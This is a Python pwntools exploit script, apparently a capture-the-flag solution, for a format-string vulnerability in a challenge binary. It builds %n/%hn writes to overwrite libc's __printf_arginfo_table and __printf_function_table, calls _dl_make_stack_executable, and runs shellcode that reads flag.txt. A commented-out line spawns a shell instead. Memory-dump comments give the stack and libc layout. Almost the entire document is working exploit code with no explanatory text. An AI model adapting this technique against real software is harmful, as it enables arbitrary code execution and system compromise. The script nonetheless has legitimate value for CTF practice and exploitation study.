#!/usr/bin/env python3

from pwn import *

context.clear(arch='amd64', os='linux')

BIN = './chall'
LIBC = './libc.so.6'

MAXSZ = 0x20

def start():
  global io
  io = remote('localhost', 31337) if args.LOCAL else remote(sys.argv[1], int(sys.argv[2]))
  io.recvline()

def stop():
  global io
  io.close()

def run(fmt, check=True):
  log.debug(f'run @ fmt @ {fmt}')
  assert(len(fmt) < MAXSZ)
  io.send(fmt.encode())
  if check:
    io.recvuntil(b'Still not pwn3d...\n')

'''
Stack before snprintf call
First qword is available as 4th snprintf argument (%4$p)
pwndbg> x /32gx $rsp
0x7ffdcda095b0: 0x0000000000000000      0x00007ffdcda096f8
0x7ffdcda095c0: 0x00007ffdcda095d0      0x000064e02930240d
0x7ffdcda095d0: 0x00007ffdcda09670      0x000077c1d8f945b5
0x7ffdcda095e0: 0x000077c1d91c2000      0x00007ffdcda096f8
0x7ffdcda095f0: 0x00000001cda0afb3      0x000064e0293023ff
0x7ffdcda09600: 0x0000000000000000      0x08b66a6e0aae8074
0x7ffdcda09610: 0x00007ffdcda096f8      0x0000000000000001
0x7ffdcda09620: 0x000077c1d91fe000      0x000064e029304d68
0x7ffdcda09630: 0x08b66a6e0d8e8074      0x18ce40ddac908074
0x7ffdcda09640: 0x00007ffd00000000      0x0000000000000000
0x7ffdcda09650: 0x0000000000000000      0x0000000000000000
0x7ffdcda09660: 0x00007ffdcda096f8      0x8a3c88adcdcbd500
0x7ffdcda09670: 0x00007ffdcda096d0      0x000077c1d8f94668
0x7ffdcda09680: 0x00007ffdcda09708      0x000064e029304d68
0x7ffdcda09690: 0x000064e0293023ff      0x00007ffdcda09708
0x7ffdcda096a0: 0x0000000000000000      0x0000000000000000
pwndbg> leakfind -d 1 -o 0x300 $rsp
0x7ffdcda095b0+0x8 —▸ 0x7ffdcda096f8 [stack]
0x7ffdcda095b0+0x10 —▸ 0x7ffdcda095d0 [stack]
0x7ffdcda095b0+0x18 —▸ 0x64e02930240d /app/chall
0x7ffdcda095b0+0x20 —▸ 0x7ffdcda09670 [stack]
0x7ffdcda095b0+0x28 —▸ 0x77c1d8f945b5 /usr/lib/x86_64-linux-gnu/libc.so.6
0x7ffdcda095b0+0x30 —▸ 0x77c1d91c2000 /usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
0x7ffdcda095b0+0x48 —▸ 0x64e0293023ff /app/chall
0x7ffdcda095b0+0x70 —▸ 0x77c1d91fe000 /usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2
0x7ffdcda095b0+0x78 —▸ 0x64e029304d68 /app/chall
0x7ffdcda095b0+0xc0 —▸ 0x7ffdcda096d0 [stack]
0x7ffdcda095b0+0xc8 —▸ 0x77c1d8f94668 /usr/lib/x86_64-linux-gnu/libc.so.6
0x7ffdcda095b0+0xd0 —▸ 0x7ffdcda09708 [stack]
0x7ffdcda095b0+0x100 —▸ 0x64e0293020e0 /app/chall
0x7ffdcda095b0+0x108 —▸ 0x7ffdcda096f0 [stack]
0x7ffdcda095b0+0x128 —▸ 0x64e029302101 /app/chall
0x7ffdcda095b0+0x130 —▸ 0x7ffdcda096e8 [stack]
0x7ffdcda095b0+0x148 —▸ 0x7ffdcda0ae9a [stack]
0x7ffdcda095b0+0x158 —▸ 0x7ffdcda0aea2 [stack]
0x7ffdcda095b0+0x160 —▸ 0x7ffdcda0aeb8 [stack]
0x7ffdcda095b0+0x168 —▸ 0x7ffdcda0aed2 [stack]
0x7ffdcda095b0+0x170 —▸ 0x7ffdcda0aedd [stack]
0x7ffdcda095b0+0x178 —▸ 0x7ffdcda0aef2 [stack]
0x7ffdcda095b0+0x180 —▸ 0x7ffdcda0af0c [stack]
0x7ffdcda095b0+0x188 —▸ 0x7ffdcda0af22 [stack]
0x7ffdcda095b0+0x190 —▸ 0x7ffdcda0af36 [stack]
0x7ffdcda095b0+0x198 —▸ 0x7ffdcda0af78 [stack]
0x7ffdcda095b0+0x1a0 —▸ 0x7ffdcda0af87 [stack]
0x7ffdcda095b0+0x1a8 —▸ 0x7ffdcda0af90 [stack]
0x7ffdcda095b0+0x1b0 —▸ 0x7ffdcda0af9d [stack]
0x7ffdcda095b0+0x1b8 —▸ 0x7ffdcda0afa9 [stack]
0x7ffdcda095b0+0x1c0 —▸ 0x7ffdcda0afb5 [stack]
0x7ffdcda095b0+0x1c8 —▸ 0x7ffdcda0afc1 [stack]
0x7ffdcda095b0+0x1e0 —▸ 0x7ffdcdb71000 [vdso]
0x7ffdcda095b0+0x230 —▸ 0x64e029301040 /app/chall
0x7ffdcda095b0+0x2e0 —▸ 0x7ffdcda098f9 [stack]
pwndbg> p /x $base("libc")
$1 = 0x77c1d8f6a000
'''

def const_write16(control_arg, value):
  assert(0 <= value < (1 << 16))
  if value == 0:
    run(f'%{control_arg}$hn')
  else:
    run(f'%{value}c%{control_arg}$hn')

def relative_write(control_arg, base_arg, addition):
  if addition < 0:
    assert(addition > -(1<<16))
    addition += 1<<16
    run(f'%c%*{base_arg}$c%{control_arg}$n')
    run(f'%{addition}c%*{base_arg}$c%{control_arg}$hn')
  else:
    run(f'%{addition}c%*{base_arg}$c%{control_arg}$n')

def prepare_stack_pointer(offset_from_main_rsp):
  relative_write(8, 8, offset_from_main_rsp - 0xc0)

def stack_write16(offset_from_main_rsp, value):
  prepare_stack_pointer(offset_from_main_rsp)
  const_write16(28, value)

def relative_stack_write(offset_from_main_rsp, base_arg, value):
  prepare_stack_pointer(offset_from_main_rsp)
  relative_write(28, base_arg, value)

def prepare_libc_pointer(offset_from_libc_start):
  relative_stack_write(0xc8, 9, offset_from_libc_start - 0x2a5b5)

def libc_write16(offset_from_libc_start, value):
  prepare_libc_pointer(offset_from_libc_start)
  const_write16(29, value)

def relative_libc_write(offset_from_libc_start, base_arg, value):
  prepare_libc_pointer(offset_from_libc_start)
  relative_write(29, base_arg, value)

def try_luck():
  libc_write16(0x2146E8+0x04, 0x1337)
  relative_stack_write(0x100, 8, -0xc0 + 0x100)
  stack_write16(0x104, 0x7ffe)
  const_write16(36, 0x1337)
  stack_write16(-0x2000, 0x1337)

def stack_write(offset, data):
  while len(data) > 0:
    stack_write16(offset, u16(data[:0x02].ljust(2, b'\x00')))
    offset += 0x02
    data    = data[0x02:]

def dbg():
  pause()
  run('dbg')

def shellcode():
  sc  = ''
  sc += shellcraft.echo("s41nt0l3xus")
  sc += shellcraft.cat("flag.txt");
  #sc += shellcraft.sh()
  return asm(sc)

def xpl01t():

  libc = ELF(LIBC)

  while True:
    start() 

    try:
      try_luck()
    except EOFError:
      stop()
      continue
    
    # Store shellcode
    stack_write(-0x2000, shellcode())

    # Write stack address fake arginfo table at __printf_arginfo_table
    relative_libc_write(0x2146E8, 8, -0xc0 + 0x30 - ord('A') * 0x08)
    libc_write16(0x2146E8+0x04, 0x7ffe)

    relative_stack_write(0x30, 10, 0x50E0)        # %A -> call _dl_make_stack_executable
    relative_stack_write(0x38, 8, -0xc0 - 0x2000) # %B -> call shellcode

    # Write something to __printf_function_table to force call arginfo functions
    libc_write16(0x2146E0, 0x1337)

    # Call functions from fake __printf_arginfo_table
    io.send(b'%A%B')

    # pwn3d
    io.recvuntil(b's41nt0l3xus')
    io.interactive()
    exit()

if __name__ == '__main__':
  xpl01t()
